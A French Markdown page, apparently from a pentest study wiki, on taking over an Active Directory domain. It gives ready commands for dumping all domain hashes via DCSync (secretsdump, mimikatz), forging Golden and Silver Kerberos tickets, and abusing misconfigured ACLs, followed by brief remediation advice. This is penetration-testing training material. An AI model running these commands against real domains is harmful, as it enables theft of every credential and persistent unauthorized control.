---
technique: "Domination du domaine — DCSync, Golden & Silver Ticket"
os: Windows / AD
categorie: Compromission du domaine
tags: [ad, active-directory, dcsync, golden-ticket, persistence]
---

> [[HOME]] · [[00-Methodologie-AD-Pentest]]
>
> Étape 6 : contrôle total du domaine

# Domination du domaine — DCSync, Golden & Silver Ticket

Principe : une fois qu'on a un compte **privilégié** (Domain Admin, ou un compte avec les bons droits de réplication), on récupère **tous les secrets du domaine** et on se forge une **persistance totale**.

---

## 1. DCSync
Abuser du droit de **réplication** (Replicating Directory Changes) pour demander au DC les **hashes de n'importe quel compte** — comme si on était un autre DC. Possède ce droit : Domain Admins, Enterprise Admins, et tout principal avec une ACL le permettant (BloodHound → "DCSync Rights").

```bash
# Dump de tous les hashes du domaine (impacket)
secretsdump.py domaine.local/DomainAdmin:pass@<IP_DC> -just-dc

# Cibler un seul compte (ex : krbtgt, pour le Golden Ticket)
secretsdump.py domaine.local/DA:pass@<IP_DC> -just-dc-user krbtgt

# Depuis Windows (mimikatz)
lsadump::dcsync /domain:domaine.local /user:krbtgt
```
Ce qu'on vise en priorité : le hash du compte **`krbtgt`** → clé du Golden Ticket.

---

## 2. Golden Ticket
Avec le hash du compte **`krbtgt`**, on **forge un TGT** valide pour **n'importe quel utilisateur** (y compris un Domain Admin qui n'existe pas). Persistance quasi totale (valide tant que krbtgt ne change pas).

```bash
# impacket
ticketer.py -nthash <hash_krbtgt> -domain-sid <SID_domaine> -domain domaine.local Administrateur
export KRB5CCNAME=Administrateur.ccache
psexec.py -k -no-pass domaine.local/Administrateur@<DC>

# mimikatz
kerberos::golden /user:Administrateur /domain:domaine.local /sid:<SID> /krbtgt:<hash> /ptt
```

---

## 3. Silver Ticket
Avec le hash d'un **compte de service** (ou d'une machine), on forge un **TGS** pour **un service précis** (CIFS, HTTP, MSSQL...). Plus discret que le Golden (ne passe pas par le DC), mais limité à ce service.

```bash
kerberos::golden /user:Administrateur /domain:domaine.local /sid:<SID> \
  /target:<serveur> /service:cifs /rc4:<hash_machine> /ptt
```

---

## 4. Abus d'ACL (chemin fréquent vers DCSync)
BloodHound révèle souvent un chemin via des droits mal configurés :
- **GenericAll / GenericWrite** sur un user → reset de son mot de passe (`net rpc password`, `Set-DomainUserPassword`)
- **WriteDACL** sur le domaine → s'auto-attribuer les droits DCSync
- **ForceChangePassword** → changer le mot de passe d'un compte cible

---

## Le bon ordre
1. Compte privilégié obtenu → **DCSync** pour le hash de **krbtgt** (et de l'Administrateur).
2. Avec l'Administrateur : accès au DC (PtH / PtT) → **objectif atteint**.
3. Golden Ticket = persistance (utile en vrai, rarement nécessaire pour valider un examen).

## Remédiation
- Limiter les droits de réplication, surveiller les DCSync (event 4662).
- **Changer krbtgt deux fois** après compromission.
- Auditer les ACL du domaine (BloodHound côté défense).
